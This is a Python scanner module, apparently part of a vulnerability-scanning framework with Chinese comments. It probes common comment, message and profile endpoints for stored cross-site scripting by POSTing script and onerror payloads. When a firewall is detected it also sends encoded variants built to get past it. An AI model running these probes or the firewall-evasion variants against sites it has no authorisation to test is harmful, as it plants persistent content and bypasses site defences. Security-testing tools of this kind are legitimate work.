"""
存储型 XSS 检测 POC
检测存储型跨站脚本攻击（评论/留言/资料等持久化注入点）
"""
from modules.poc.base import BasePOC
from modules.poc.base import ScanResult
from core.config import SEVERITY_HIGH
import re
import uuid


class XSSStoredPOC(BasePOC):
    tags = ["xss"]
    name = "存储型XSS检测"
    severity = SEVERITY_HIGH
    category = "XSS"

    async def check(self):
        # 存储型XSS难以通过被动扫描检测，这里检测常见存储点是否过滤
        test_markers = [
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "\"><script>alert(1)</script>",
        ]

        # WAF 检测 → 生成 Ghost Bits 编码变体
        if self.http.waf_detected:
            for m in list(test_markers):
                try:
                    test_markers.extend(self.encode_payload(m))
                except Exception:
                    pass

        # 检测常见存储型XSS入口点
        endpoints = [
            "/comment", "/api/comment", "/message", "/api/message",
            "/feedback", "/api/feedback", "/post", "/api/post",
            "/reply", "/api/reply", "/user/profile", "/api/profile",
        ]

        for endpoint in endpoints:
            url = self._build_url(endpoint)
            for marker in test_markers[:3 if not self.http.waf_detected else 6]:  # WAF 时多用几个变体
                try:
                    # 尝试POST提交
                    resp = await self.http.post(url, data={"content": marker, "message": marker})
                    if resp and resp.get("status", 0) not in [404, 405, 403]:
                        # 检查响应中是否有未过滤的payload
                        body = resp.get("text", "")
                        if marker in body:
                            self.logger.add_result(ScanResult(
                                module="漏洞扫描",
                                name=self.name,
                                severity=self.severity,
                                target=url,
                                detail=f"存储型XSS：端点 {endpoint} 未过滤 '<' '>' 字符",
                                evidence=f"提交内容: {marker[:30]}..., 响应包含未过滤内容",
                                solution="对所有用户输入进行HTML编码，使用CSP策略，实施XSS审计"
                            ))
                            return True
                except Exception:
                    continue

        return None